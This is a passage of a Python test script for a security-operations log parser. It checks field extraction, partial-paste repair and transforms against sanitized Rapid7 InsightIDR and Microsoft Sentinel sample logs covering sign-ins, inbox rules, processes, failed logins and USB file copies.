import base64
import json
import os
import re
import sqlite3
import tempfile

from parser_core import (
    parse_kv_text, parse_syslog_text, field_preview,
    DB, FieldMapper, fill_template, get_field_value, CANONICAL_FIELDS, INCIDENT_STATUSES, TRANSFORMS,
    find_unresolved_tag_spans, remove_unresolved_tags, sanitize_text, SANITIZE_CATEGORIES, SANITIZE_CATEGORY_LABELS,
    TEXT_TOOL_OPERATIONS, apply_text_tools,
    text_tool_base64_decode, text_tool_hex_decode, text_tool_url_decode,
    text_tool_extract_emails, text_tool_extract_ips, text_tool_extract_paths, text_tool_remove_whitespace,
    text_tool_sort_alphabetically, text_tool_remove_duplicates, text_tool_defang,
    text_tool_convert_utc, find_utc_timestamps, us_local_time,
    parse_json_blobs_verbose, virustotal_url, filled_fields_first, guess_text_tool, split_log_entries, get_path,
    check_output_before_copy, parse_entity_table, parse_alert_text, text_tool_extract_entities,
    unwrap_embedded_json, get_field_value,
    find_misspelled_word_spans, spelling_suggestions,
    SEED_QUERY_TEMPLATES, LEGACY_SEED_QUERY_TEMPLATES, extract_ir_agent_summary, html_fragment_to_text, parse_ai_sections,
    normalize_template_import, AI_TEXT_ITEMS, SEED_AI_PROMPTS,
)

HERE = os.path.dirname(os.path.abspath(__file__))
mapper = FieldMapper(os.path.join(HERE, "field_mappings.json"))


def check(name, cond):
    status = "PASS" if cond else "FAIL"
    print(f"[{status}] {name}")
    if not cond:
        raise SystemExit(1)


# ---------------------------------------------------------------------
# Real Rapid7 InsightIDR sample logs (sanitized values as provided)
# ---------------------------------------------------------------------

O365_AUTH_LOG = {
    "timestamp": "2026-07-02T17:43:45.000Z",
    "user": "jdoe@contoso.com",
    "geoip_city": "San Diego",
    "geoip_country_code": "US",
    "geoip_country_name": "United States",
    "geoip_organization": "Cox Business",
    "geoip_region": "CA",
    "geoip_connection_type": "Corporate",
    "account": "jdoe@contoso.com",
    "result": "SUCCESS",
    "source_ip": "203.0.113.10",
    "service": "o365",
    "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Safari/537.36 Edg/149.0.0.0 OS/10.0.22631",
    "source_json": {
        "CreationTime": "2026-07-02T17:43:45",
        "Id": "00000000-0000-4000-8000-000000000014",
        "Operation": "UserLoggedIn",
        "OrganizationId": "00000000-0000-4000-8000-000000000011",
        "RecordType": 15,
        "ResultStatus": "Success",
        "UserKey": "00000000-0000-4000-8000-000000000021",
        "UserType": 0,
        "Version": 1,
        "Workload": "AzureActiveDirectory",
        "ClientIP": "203.0.113.10",
        "ObjectId": "00000000-0000-4000-8000-000000000001",
        "UserId": "jdoe@contoso.com",
        "AzureActiveDirectoryEventType": 1,
        "ExtendedProperties": [
            {"Name": "ResultStatusDetail", "Value": "Success"},
            {"Name": "UserAgent", "Value": "Mozilla/5.0 ..."},
            {"Name": "RequestType", "Value": "Login:reprocess"}
        ],
        "ModifiedProperties": [],
        "Actor": [
            {"ID": "00000000-0000-4000-8000-000000000021", "Type": 0},
            {"ID": "jdoe@contoso.com", "Type": 5}
        ],
        "ActorContextId": "00000000-0000-4000-8000-000000000011",
        "ActorIpAddress": "203.0.113.10",
        "Target": [{"ID": "00000000-0000-4000-8000-000000000001", "Type": 0}],
        "TargetContextId": "00000000-0000-4000-8000-000000000011",
        "ApplicationId": "00000000-0000-4000-8000-000000000001",
        "DeviceProperties": [
            {"Name": "Id", "Value": "00000000-0000-4000-8000-000000000019"},
            {"Name": "DisplayName", "Value": "JDOE-LAPTOP"},
            {"Name": "OS", "Value": "Windows10"},
            {"Name": "BrowserType", "Value": "Edge"},
            {"Name": "IsCompliant", "Value": "True"},
            {"Name": "IsCompliantAndManaged", "Value": "True"},
            {"Name": "TrustType", "Value": "1"},
            {"Name": "SessionId", "Value": "00000000-0000-4000-8000-000000000002"}
        ],
        "ErrorNumber": "0"
    },
    "entry_id": "00000000-0000-4000-8000-000000000005"
}

O365_INBOX_RULE_LOG = {
    "timestamp": "2026-06-26T20:43:43.000Z",
    "source_user": "jdoe@contoso.com",
    "service": "o365",
    "action": "New-InboxRule",
    "source_account": "",
    "source_json": {
        "CreationTime": "2026-06-26T20:43:43",
        "Id": "00000000-0000-4000-8000-000000000017",
        "Operation": "New-InboxRule",
        "OrganizationId": "00000000-0000-4000-8000-000000000011",
        "RecordType": 1,
        "ResultStatus": "True",
        "UserKey": "jdoe@contoso.com",
        "UserType": 2,
        "Version": 1,
        "Workload": "Exchange",
        "ClientIP": "203.0.113.20",
        "ObjectId": "NAMPR01A011.PROD.OUTLOOK.COM/.../survey",
        "UserId": "jdoe@contoso.com",
        "Parameters": [
            {"Name": "AlwaysDeleteOutlookRulesBlob", "Value": "False"},
            {"Name": "Force", "Value": "False"},
            {"Name": "MoveToFolder", "Value": "survey"},
            {"Name": "Name", "Value": "survey"},
            {"Name": "SubjectContainsWords", "Value": "completed survey"},
            {"Name": "StopProcessingRules", "Value": "True"}
        ],
        "RequestId": "00000000-0000-4000-8000-000000000013"
    },
    "entry_id": "00000000-0000-4000-8000-000000000004"
}

PROCESS_LOG = {
    "hostname": "WORKSTATION-07",
    "dns_domain": "contoso.com",
    "os_type": "WINDOWS",
    "r7_hostid": "88e6ace6eda45ef9ea7407d08d0bb7a2",
    "process": {
        "start_time": "2026-07-02T17:53:16.233Z",
        "name": "svchost.exe",
        "pid": 18020,
        "exe_path": "C:\\Windows\\System32\\svchost.exe",
        "working_dir": "C:\\WINDOWS\\system32\\",
        "cmd_line": "C:\\WINDOWS\\System32\\svchost.exe -k LocalServiceNetworkRestricted -p -s lmhosts",
        "username": "NT AUTHORITY\\LOCAL SERVICE",
        "session": 0,
        "exe_file": {
            "owner": "NT SERVICE\\TrustedInstaller",
            "hashes": {
                "md5": "8ec922c7a58a8701ab481b7be9644536",
                "sha256": "949bfb5b4c7d58d92f3f9c5f8ec7ca4ceaffd10ec5f0020f0a987c472d61c54b",
                "sha1": "3f64c98f22da277a07cab248c44c56eedb796a81"
            },
            "signing_status": "SIGNED_VALID",
            "signing_chain": [
                {"subject": "C=US, S=Washington, L=Redmond, O=Microsoft Corporation, CN=Microsoft Windows Publisher"}
            ]
        },
        "hash_reputation": {"reputation": "Known", "threat_level": "None"}
    },
    "parent_process": {
        "start_time": "2026-04-06T08:25:13.666Z",
        "name": "services.exe",
        "pid": 1056,
        "exe_path": "C:\\Windows\\System32\\services.exe",
        "username": "NT AUTHORITY\\SYSTEM",
        "exe_file": {
            "hashes": {"sha256": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"}
        }
    },
    "endpoint_id": "88e6ace6eda45ef9ea7407d08d0bb7a2",
    "endpoint_vendor": "Rapid7",
    "entry_id": "00000000-0000-4000-8000-000000000012"
}

# --- O365 authentication (Rapid7 InsightIDR) ---
r = mapper.parse(json.dumps(O365_AUTH_LOG))
check("rapid7 o365 signin detect", r["label"] == "Ingress Authentication")
check("rapid7 o365 signin user", r["canonical"]["user"] == "jdoe@contoso.com")
check("rapid7 o365 signin domain (via transform)", r["canonical"]["domain"] == "contoso.com")
check("rapid7 o365 signin host (Name=Value lookup)", r["canonical"]["host"] == "JDOE-LAPTOP")
check("rapid7 o365 signin src_ip", r["canonical"]["src_ip"] == "203.0.113.10")
check("rapid7 o365 signin geoip_city", r["canonical"]["geoip_city"] == "San Diego")
check("rapid7 o365 signin geoip_org", r["canonical"]["geoip_org"] == "Cox Business")
check("rapid7 o365 signin request_type (nested Name=Value)", r["canonical"]["request_type"] == "Login:reprocess")
check("rapid7 o365 signin device_compliant", r["canonical"]["device_compliant"] == "True")
check("rapid7 o365 signin device_trust_type", r["canonical"]["device_trust_type"] == "1")
check("rapid7 o365 signin event_id", r["canonical"]["event_id"] == "UserLoggedIn")
check("rapid7 o365 signin field_order includes geoip_city", "geoip_city" in r["field_order"])

# --- Azure AD / Entra ID sign-in log. This SIEM wraps Azure AD/Entra ID
# sign-in events in the same outer envelope as O365 auth logs (top-level
# geoip_*/user/result/etc., with the raw provider payload nested under
# source_json), just with a different internal source_json shape
# (source_json.properties.* instead of O365's DeviceProperties/Operation).
# From a SOC perspective these are processed identically, so this SIEM's
# Azure sign-ins are detected and parsed by the SAME rapid7_o365_signin
# profile rather than a separate one - real sanitized sample provided by
# the analyst. ---
AZURE_SIGNIN_LOG = {
    "timestamp": "2026-06-03T17:50:55.308Z",
    "user": "sanitized",
    "geoip_city": "Corona",
    "geoip_country_code": "US",
    "geoip_country_name": "United States",
    "geoip_organization": "Spectrum",
    "geoip_region": "CA",
    "geoip_connection_type": "Cable/DSL",
    "account": "sanitized",
    "result": "SUCCESS",
    "source_ip": "sanitized",
    "service": "AZURE_AD",
    # Real Rapid7-normalized Azure AD sign-in logs share the same outer
    # envelope as the O365 shape (see RAPID7_O365_LOG above), including
    # this top-level user_agent - without it here, this fixture doesn't
    # exact-match rapid7_o365_signin's detect_keys and instead collides
    # with sentinel_signin's (UserPrincipalName/AppDisplayName/IPAddress
    # all happen to appear, case-insensitively, nested under
    # source_json.properties below).
    "user_agent": "Windows-AzureAD-Authentication-Provider/1.0",
    "source_json": {
        "time": "2026-06-03T17:50:55.3087318Z",
        "resourceId": "sanitized",
        "operationName": "Sign-in activity",
        "operationVersion": "1.0",
        "category": "SignInLogs",
        "tenantId": "00000000-0000-4000-8000-000000000007",
        "resultType": "0",
        "resultSignature": "SUCCESS",
        "durationMs": 0,
        "callerIpAddress": "203.0.113.50",
        "correlationId": "00000000-0000-4000-8000-000000000009",
        "identity": "sanitized",
        "level": "4",
        "location": "US",
        "properties": {
            "id": "00000000-0000-4000-8000-000000000018",
            "createdDateTime": "2026-06-03T16:11:03.3214919+00:00",
            "userDisplayName": "sanitized",
            "userPrincipalName": "sanitized",
            "userId": "00000000-0000-4000-8000-000000000020",
            "appId": "00000000-0000-4000-8000-000000000006",
            "appDisplayName": "Windows Sign In",
            "ipAddress": "sanitized",
            "status": {
                "errorCode": 0,
                "additionalDetails": "MFA requirement satisfied by claim in the token"
            },
            "clientAppUsed": "Mobile Apps and Desktop clients",
            "userAgent": "Windows-AzureAD-Authentication-Provider/1.0",
            "deviceDetail": {
                "deviceId": "00000000-0000-4000-8000-000000000008",
                "displayName": "sanitized-device",
                "operatingSystem": "Windows",
                "browser": "",
                "isCompliant": True,
                "isManaged": True,
                "trustType": "Azure AD joined"
            },
            "location": {
                "city": "Corona",
                "state": "California",
                "countryOrRegion": "US"
            },
            "authenticationDetails": [
                {
                    "authenticationStepDateTime": "2026-06-03T16:11:03.3214919+00:00",
                    "authenticationMethod": "Password",
                    "authenticationMethodDetail": "Password Hash Sync",
                    "succeeded": True,
                    "authenticationStepResultDetail": "Correct password",
                    "authenticationStepRequirement": "",
                    "StatusSequence": 0,
                    "RequestSequence": 1
                }
            ],
            "authenticationRequirement": "singleFactorAuthentication",
            "isInteractive": True,
            "userType": "Member"
        }
    },
    "r7_context": {
        "user": {"type": "user", "rrn": "rrn:uba:us:00000000-0000-4000-8000-000000000010:user:3S0CS8370NY1", "name": "sanitized"},
        "account": {"type": "account", "rrn": "rrn:uba:us:00000000-0000-4000-8000-000000000010:account:ERVA2PJ2AWBJ", "name": "sanitized@example.com"}
    },
    "entry_id": "00000000-0000-4000-8000-000000000015"
}

ra = mapper.parse(json.dumps(AZURE_SIGNIN_LOG))
check("azure ad signin detected by merged o365 profile", ra["label"] == "Ingress Authentication")
check("azure ad signin matched exactly", ra["matched"] is True)
check("azure ad signin user", ra["canonical"]["user"] == "sanitized")
check("azure ad signin domain blank (no @ in sanitized user)", ra["canonical"]["domain"] == "")
check("azure ad signin src_ip", ra["canonical"]["src_ip"] == "sanitized")
check("azure ad signin result", ra["canonical"]["result"] == "SUCCESS")
check("azure ad signin geoip_city", ra["canonical"]["geoip_city"] == "Corona")
check("azure ad signin geoip_org", ra["canonical"]["geoip_org"] == "Spectrum")
check("azure ad signin service", ra["canonical"]["service"] == "AZURE_AD")
check("azure ad signin event_id falls back to operationName", ra["canonical"]["event_id"] == "Sign-in activity")
check("azure ad signin host falls back to deviceDetail.displayName", ra["canonical"]["host"] == "sanitized-device")
check("azure ad signin device_os falls back to deviceDetail.operatingSystem", ra["canonical"]["device_os"] == "Windows")
check("azure ad signin device_compliant falls back to deviceDetail.isCompliant", ra["canonical"]["device_compliant"] == "True")
check("azure ad signin device_managed falls back to deviceDetail.isManaged", ra["canonical"]["device_managed"] == "True")
check("azure ad signin device_trust_type falls back to deviceDetail.trustType", ra["canonical"]["device_trust_type"] == "Azure AD joined")
check("azure ad signin device_browser blank (empty string in source)", ra["canonical"]["device_browser"] == "")
check("azure ad signin azure_app_display_name", ra["canonical"]["azure_app_display_name"] == "Windows Sign In")
check("azure ad signin azure_user_agent", ra["canonical"]["azure_user_agent"] == "Windows-AzureAD-Authentication-Provider/1.0")
check("azure ad signin azure_device_id", ra["canonical"]["azure_device_id"] == "00000000-0000-4000-8000-000000000008")
check("azure ad signin azure_auth_method", ra["canonical"]["azure_auth_method"] == "Password")
check("azure ad signin azure_auth_step_result_detail", ra["canonical"]["azure_auth_step_result_detail"] == "Correct password")
check("azure ad signin azure_auth_requirement", ra["canonical"]["azure_auth_requirement"] == "singleFactorAuthentication")

check("azure_ad_signin standalone profile has been removed", not any(p["id"] == "azure_ad_signin" for p in mapper.config["profiles"]))

# --- get_field_value: '||' fallback candidate support, in isolation from
# any profile (this is what lets one canonical field be shared correctly
# between the O365 and Azure AD shapes under the merged profile above) ---
check(
    "get_field_value fallback picks the first candidate that resolves",
    get_field_value({"a": {"b": "first"}, "c": {"d": "second"}}, "a.b||c.d") == "first",
)
check(
    "get_field_value fallback falls through to the second candidate when the first is missing",
    get_field_value({"c": {"d": "second"}}, "a.b||c.d") == "second",
)
check(
    "get_field_value fallback returns None when no candidate resolves",
    get_field_value({}, "a.b||c.d") is None,
)
check(
    "get_field_value fallback applies a transform on whichever candidate wins",
    get_field_value({"c": "second@example.com"}, "a.b::domain_from_email||c::domain_from_email") == "example.com",
)

# --- Partial paste: analyst pastes only the top fields of an O365 auth
# log, missing the outer { } braces AND missing one of rapid7_o365_signin's
# 3 current detect_keys (user_agent, geoip_connection_type, user) -
# geoip_connection_type isn't in this fragment, leaving 2 of 3 present,
# right at the majority/partial-match threshold. Should still repair +
# detect. ---
PARTIAL_O365_AUTH_PASTE = (
    '  "timestamp" : "2026-06-30T12:34:57.000Z",\n'
    '  "user" : "sanitized",\n'
    '  "geoip_country_code" : "US",\n'
    '  "geoip_country_name" : "United States",\n'
    '  "geoip_organization" : "HostPapa",\n'
    '  "account" : "sanitized",\n'
    '  "result" : "SUCCESS",\n'
    '  "source_ip" : "sanitized",\n'
    '  "service" : "o365",\n'
    '  "user_agent" : "Mozilla/5.0 (Windows NT 10.0; Win64; x64) '
    'AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Safari/537.36",\n'
)
rp = mapper.parse(PARTIAL_O365_AUTH_PASTE)
check("partial paste still detects the right profile", rp["label"] == "Ingress Authentication")
check("partial paste still matched", rp["matched"] is True)
check("partial paste extracts user", rp["canonical"]["user"] == "sanitized")
check("partial paste extracts result", rp["canonical"]["result"] == "SUCCESS")
check("partial paste extracts geoip_org", rp["canonical"]["geoip_org"] == "HostPapa")
check("partial paste leaves un-pasted field blank, not an error", rp["canonical"]["host"] == "")
check("partial paste warns about brace repair", any("braces" in w for w in rp["warnings"]))
check("partial paste warns about partial detection", any("partial paste of that log type" in w for w in rp["warnings"]))

# A single stray '#' or unrelated fragment shouldn't falsely match any
# real profile via the partial-match fallback.
junk = '"foo": "bar", "note": "not a real log"'
rj = mapper.parse(junk)
check("unrelated fragment does not falsely match a real profile", rj["matched"] is False)

# --- Unescaped-backslash repair: a raw Windows file path/command line
# (e.g. from a Windows Security event pulled into a SIEM export) pasted
# with its backslashes never escaped is invalid JSON on its own, even
# though it looks complete (matched braces). This is a very common,
# real-world paste an analyst hits - the fix should recover the FULL
# nested structure (not just a flat best-effort scrape). ---
WINDOWS_PATH_LOG_RAW = (
    '{\n'
    '  "timestamp": "2026-07-08T13:34:45.443Z",\n'
    '  "service_name": "BcastDVRUserService_1e3c14",\n'
    '  "service_cmdline": "C:\\WINDOWS\\system32\\svchost.exe -k BcastDVRUserService",\n'
    '  "r7_hostid": "51be7a40890bd518cb194b7bc4d181bc",\n'
    '  "source_json": {\n'
    '    "eventCode": 4697,\n'
    '    "isDomainController": false,\n'
    '    "eventData": {\n'
    '      "ServiceFileName": "C:\\WINDOWS\\system32\\svchost.exe -k BcastDVRUserService",\n'
    '      "ClientProcessId": "2676"\n'
    '    }\n'
    '  },\n'
    '  "entry_id": "00000000-0000-4000-8000-000000000003"\n'
    '}\n'
)
try:
    json.loads(WINDOWS_PATH_LOG_RAW)
    _windows_path_log_is_invalid_on_its_own = False
except json.JSONDecodeError:
    _windows_path_log_is_invalid_on_its_own = True
check(
    "sanity: unescaped Windows path really is invalid JSON on its own",
    _windows_path_log_is_invalid_on_its_own,
)
wp_objs, wp_method = parse_json_blobs_verbose(WINDOWS_PATH_LOG_RAW)
check("unescaped-backslash repair returns exactly one object", len(wp_objs) == 1)
check("unescaped-backslash repair reports the right repair_method", wp_method == "unescaped_backslashes")
check(
    "unescaped-backslash repair preserves the literal path text",
    wp_objs[0]["service_cmdline"] == r"C:\WINDOWS\system32\svchost.exe -k BcastDVRUserService",
)
check(
    "unescaped-backslash repair preserves NESTED structure (not a flat scrape)",
    wp_objs[0]["source_json"]["eventData"]["ServiceFileName"]
    == r"C:\WINDOWS\system32\svchost.exe -k BcastDVRUserService",
)
check("unescaped-backslash repair leaves a real int untouched", wp_objs[0]["source_json"]["eventCode"] == 4697)
check("unescaped-backslash repair leaves a real bool untouched", wp_objs[0]["source_json"]["isDomainController"] is False)

wp_result = mapper.parse(WINDOWS_PATH_LOG_RAW)
check(
    "unescaped-backslash repair warns the analyst to double check path fields",
    any("backslash" in w.lower() for w in wp_result["warnings"]),
)

# Text that's ALREADY valid JSON (including real escape sequences) must
# come back byte-for-byte identical from the repair function - it should
# only ever touch a backslash that isn't already a legal JSON escape.
ALREADY_VALID_WITH_ESCAPES = (
    '{"a": "line1\\nline2", "b": "tab\\there", "c": "quote\\"x\\"", "u": "caf\\u00e9"}'
)
av_objs, av_method = parse_json_blobs_verbose(ALREADY_VALID_WITH_ESCAPES)
check("valid JSON with real escapes is not touched by the repair path", av_method is None)
check("valid JSON with real escapes still parses its \\n correctly", av_objs[0]["a"] == "line1\nline2")
check("valid JSON with real escapes still parses its \\u unicode correctly", av_objs[0]["u"] == "café")

# --- O365 inbox rule (Rapid7 InsightIDR) - this used to be its own
# standalone profile but has since been merged into "Active Directory /
# Cloud Activity" (both log shapes share the same generic Rapid7-
# normalized field names and kept colliding as two separate profiles).
# O365_INBOX_RULE_LOG only has 3 of that merged profile's 6 detect_keys
# (action, source_user, source_account - it has no source_asset/
# destination_asset/destination_account, which are AD-only), so this is
# a partial/majority match rather than exact - still correctly wins over
# every other profile since nothing else scores higher on this log. ---
r2 = mapper.parse(json.dumps(O365_INBOX_RULE_LOG))
check("rapid7 inbox rule detect (now the merged Active Directory / Cloud Activity profile)", r2["label"] == "Entra")
check("rapid7 inbox rule user", r2["canonical"]["user"] == "jdoe@contoso.com")
check("rapid7 inbox rule client_ip", r2["canonical"]["client_ip"] == "203.0.113.20")
check("rapid7 inbox rule rule_name", r2["canonical"]["rule_name"] == "survey")
check("rapid7 inbox rule move_to_folder", r2["canonical"]["move_to_folder"] == "survey")
check("rapid7 inbox rule forward_to (absent -> blank)", r2["canonical"]["forward_to"] == "")
check("rapid7 inbox rule stop_processing_rules", r2["canonical"]["stop_processing_rules"] == "True")
check("rapid7 inbox rule all_parameters flattened", "MoveToFolder=survey" in r2["canonical"]["all_parameters"])
check("rapid7 inbox rule all_parameters has multiple entries", r2["canonical"]["all_parameters"].count("=") >= 5)

# --- Endpoint process (Rapid7 InsightIDR / Insight Agent) ---
r3 = mapper.parse(json.dumps(PROCESS_LOG))
check("rapid7 process detect", r3["label"] == "Endpoint Activity")
check("rapid7 process host", r3["canonical"]["host"] == "WORKSTATION-07")
check("rapid7 process name", r3["canonical"]["process"] == "svchost.exe")
check("rapid7 process cmdline", "LocalServiceNetworkRestricted" in r3["canonical"]["cmdline"])
check("rapid7 process parent", r3["canonical"]["parent_process"] == "services.exe")
check("rapid7 process sha256", r3["canonical"]["process_sha256"].startswith("949bfb5b"))
check("rapid7 process signing status", r3["canonical"]["process_signing_status"] == "SIGNED_VALID")
check("rapid7 process signer (list index lookup)", "Microsoft Windows Publisher" in r3["canonical"]["process_signer"])
check("rapid7 process parent sha256", r3["canonical"]["parent_sha256"].startswith("e3b0c442"))
check("rapid7 process working_dir", "system32" in r3["canonical"]["working_dir"])

# --- Unknown / generic format still falls back cleanly ---
unknown = {"hostname": "srv-99", "username": "bsmith", "srcip": "8.8.8.8", "note": "custom siem export"}
r4 = mapper.parse(json.dumps(unknown))
check("generic fallback used", r4["matched"] is False)
check("generic host", r4["canonical"]["host"] == "srv-99")
check("generic user", r4["canonical"]["user"] == "bsmith")

# --- Bad input ---
r5 = mapper.parse("not json at all {{{")
check("bad input handled", r5["label"] is None and r5["record_count"] == 0)

# ---------------------------------------------------------------------
# Microsoft Sentinel / Defender for Endpoint log samples (real sanitized
# values as provided by the analyst, pulled from Sentinel KQL queries /
# Sentinel alerts)
# ---------------------------------------------------------------------

# --- transform unit tests, in isolation from any profile ---
check("join_list joins a list into a '; '-separated string", TRANSFORMS["join_list"](["a", "b", "c"]) == "a; b; c")
check("join_list drops None/empty entries", TRANSFORMS["join_list"](["a", "", None, "b"]) == "a; b")
check("join_list passes a scalar value through unchanged", TRANSFORMS["join_list"]("just-one-host") == "just-one-host")
check("join_list returns '' for None", TRANSFORMS["join_list"](None) == "")

PARAMS_JSON_STRING = (
    '[{"Name":"MoveToFolder","Value":"Operations"},{"Name":"StopProcessingRules","Value":"True"}]'
)
check(
    "flatten_name_value_json_string parses a JSON-encoded string then flattens it",
    TRANSFORMS["flatten_name_value_json_string"](PARAMS_JSON_STRING) == "MoveToFolder=Operations; StopProcessingRules=True",
)
check("flatten_name_value_json_string returns '' for invalid JSON text", TRANSFORMS["flatten_name_value_json_string"]("not json") == "")
check("flatten_name_value_json_string returns '' for a non-string value", TRANSFORMS["flatten_name_value_json_string"](None) == "")

# --- Sentinel excessive failed logins (Asset Authentication alert) ---
SENTINEL_FAILED_LOGINS_LOG = {
    "EventID": 4625,
    "Account": "CONTOSO\\jdoe",
    "LogonTypeName": "3 - Network",
    "SubStatus": "0xc000006a",
    "Reason": "User logon with misspelled or bad password",
    "AccountType": "User",
    "WorkstationName": "WORKSTATION-07",
    "Process": "-",
    "StartTime": "2026-07-02T19:46:04.5496648Z",
    "EndTime": "2026-07-03T00:33:00.8958800Z",
    "Computer": ["srv-dc01.contoso.com", "srv-dc02.contoso.com"],
    "IpAddressList": ["203.0.113.10", "203.0.113.11"],
    "sum_CountToday": 51,
    "sum_CountPrev7day": 0,
    "avg_Avg7Day": "NaN",
    "timestamp": "2026-07-02T19:46:04.5496648Z",
    "NTDomain": "CONTOSO",
    "Name": "jdoe",
    "HostName": "srv-dc01",
    "DnsDomain": "contoso.com",
}
rfl = mapper.parse(json.dumps(SENTINEL_FAILED_LOGINS_LOG))
check("sentinel failed logins detect", rfl["label"] == "Asset Authentications")
check("sentinel failed logins matched exactly", rfl["matched"] is True)
check("sentinel failed logins user", rfl["canonical"]["user"] == "CONTOSO\\jdoe")
check("sentinel failed logins host aggregates Computer list via join_list", rfl["canonical"]["host"] == "srv-dc01.contoso.com; srv-dc02.contoso.com")
check("sentinel failed logins src_ip aggregates IpAddressList via join_list", rfl["canonical"]["src_ip"] == "203.0.113.10; 203.0.113.11")
check("sentinel failed logins sub_status", rfl["canonical"]["sub_status"] == "0xc000006a")
check("sentinel failed logins logon_type", rfl["canonical"]["logon_type"] == "3 - Network")
check("sentinel failed logins count_today", rfl["canonical"]["count_today"] == "51")
check("sentinel failed logins result", rfl["canonical"]["result"] == "Failure")
check("sentinel failed logins event_id", rfl["canonical"]["event_id"] == "4625")

# --- Sentinel SigninLogs (now verified against a real sample; detect_keys
# changed to UserPrincipalName/AppDisplayName/IPAddress since the real
# sample doesn't carry ResultType) ---
SENTINEL_SIGNIN_LOG = {
    "UserPrincipalName": "jdoe@contoso.com",
    "Location": "PH",
    "UserAgent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Safari/537.36",
    "IPAddress": "198.51.100.20",
    "AppDisplayName": "Office Online Core SSO",
    "MfaDetail": None,
    "DeviceDetail": {
        "deviceId": "",
        "operatingSystem": "Windows10",
        "browser": "Chrome 149.0.0",
        "isCompliant": False,
        "isManaged": False,
    },
    "LocationDetails": {
        "city": "Santa Teresita",
        "state": "Batangas",
        "countryOrRegion": "PH",
        "geoCoordinates": {"latitude": 13.866669654846191, "longitude": 120.96666717529295},
    },
}
rsi = mapper.parse(json.dumps(SENTINEL_SIGNIN_LOG))
check("sentinel signin detect", rsi["label"] == "SigninLogs")
check("sentinel signin matched exactly", rsi["matched"] is True)
check("sentinel signin user", rsi["canonical"]["user"] == "jdoe@contoso.com")
check("sentinel signin domain (via transform)", rsi["canonical"]["domain"] == "contoso.com")
check("sentinel signin src_ip", rsi["canonical"]["src_ip"] == "198.51.100.20")
# event_id is the sign-in error code (source_json.status.errorCode), which
# the real sample doesn't carry; the app name used to be crammed in here
# but now has its own "application" field.
check("sentinel signin event_id blank when no error code in the real sample", rsi["canonical"]["event_id"] == "")
check("sentinel signin application", rsi["canonical"]["application"] == "Office Online Core SSO")
check("sentinel signin location", rsi["canonical"]["location"] == "Santa Teresita")
check("sentinel signin device_os", rsi["canonical"]["device_os"] == "Windows10")
check("sentinel signin device_browser", rsi["canonical"]["device_browser"] == "Chrome 149.0.0")
check("sentinel signin device_compliant", rsi["canonical"]["device_compliant"] == "False")
# The state/region field is named geoip_region now (shared with the Rapid7
# profiles), not location_state.
check("sentinel signin geoip_region", rsi["canonical"]["geoip_region"] == "Batangas")
check("sentinel signin geo_latitude", rsi["canonical"]["geo_latitude"] == "13.866669654846191")
check("sentinel signin result blank when ResultType absent from real sample", rsi["canonical"]["result"] == "")

# --- Sentinel USB file copy (DeviceEvents), including the 'all:' prefix
# cross-record aggregation - an analyst commonly pastes one JSON object
# per file copied rather than a single record ---
SENTINEL_USB_COPY_LOG = {
    "ReportId": 118034,
    "DeviceId": "00000000-0000-4000-8000-000000000016",
    "InitiatingProcessAccountDomain": "CONTOSO",
    "InitiatingProcessAccountName": "jdoe",
    "InitiatingProcessAccountUpn": "jdoe@contoso.com",
    "FileName": "budget_2026.xlsx",
    "FolderPath": "C:\\Users\\jdoe\\Documents",
    "SHA256": "",
    "TimeGenerated": "2026-06-30T21:23:04.1627322Z",
    "SensitivityLabel": "",
    "IsAzureInfoProtectionApplied": None,
    "DeviceName": "WORKSTATION-07",
    "DriveLetter": "D:",
    "MountTime": "2026-06-30T21:20:05.9286593Z",
    "ProductName": "UDisk",
    "SerialNumber": "AA00112233",
    "Manufacturer": "General",
    "HostName": "WORKSTATION-07",
    "DnsDomain": "contoso.com",
    "FileHashAlgorithm": "SHA256",
}
rusb = mapper.parse(json.dumps(SENTINEL_USB_COPY_LOG))
check("sentinel usb copy detect", rusb["label"] == "Files Copied to USB")
check("sentinel usb copy matched exactly", rusb["matched"] is True)
check("sentinel usb copy user (upn preferred)", rusb["canonical"]["user"] == "jdoe@contoso.com")
check("sentinel usb copy domain (via transform)", rusb["canonical"]["domain"] == "contoso.com")
check("sentinel usb copy host", rusb["canonical"]["host"] == "WORKSTATION-07")
check("sentinel usb copy drive_letter", rusb["canonical"]["drive_letter"] == "D:")
check("sentinel usb copy serial_number", rusb["canonical"]["serial_number"] == "AA00112233")
check("sentinel usb copy single-record file_names (all: on one record)", rusb["canonical"]["file_names"] == "budget_2026.xlsx")
check("sentinel usb copy single-record folder_paths (all: on one record)", rusb["canonical"]["folder_paths"] == "C:\\Users\\jdoe\\Documents")

USB_COPY_MULTI_RECORD = json.dumps([
    {
        "DeviceName": "WORKSTATION-07", "DriveLetter": "D:", "MountTime": "2026-06-30T21:20:05Z",
        "SerialNumber": "AA00112233", "FileName": "budget_2026.xlsx", "FolderPath": "C:\\Users\\jdoe\\Documents",
    },
    {
        "DeviceName": "WORKSTATION-07", "DriveLetter": "D:", "MountTime": "2026-06-30T21:20:05Z",
        "SerialNumber": "AA00112233", "FileName": "employee_roster.csv", "FolderPath": "C:\\Users\\jdoe\\Desktop",
    },
])
rusbm = mapper.parse(USB_COPY_MULTI_RECORD)
check("usb copy multi-record still detects the profile", rusbm["label"] == "Files Copied to USB")
check(
    "usb copy multi-record 'all:FileName' aggregates every pasted record",
    rusbm["canonical"]["file_names"] == "budget_2026.xlsx; employee_roster.csv",
)
check(
    "usb copy multi-record 'all:FolderPath' aggregates every pasted record",
    rusbm["canonical"]["folder_paths"] == "C:\\Users\\jdoe\\Documents; C:\\Users\\jdoe\\Desktop",
)
check(
    "usb copy multi-record warning names the aggregated fields",
    any("file_names, folder_paths were aggregated across all 2 records" in w for w in rusbm["warnings"]),
)

# --- Sentinel OfficeActivity (Exchange Admin / Inbox Rule operation) -
# Parameters arrives as a JSON-encoded STRING (double-serialized by the
# O365 Management Activity API), not a real nested array ---
SENTINEL_OFFICE_ACTIVITY_LOG = {
    "RecordType": "ExchangeAdmin",
    "TimeGenerated": "2026-06-26T19:43:53.0000000Z",
    "Operation": "New-InboxRule",
    "OrganizationId": "00000000-0000-4000-8000-000000000011",
    "UserType": "Admin",
    "UserKey": "jdoe@contoso.com",
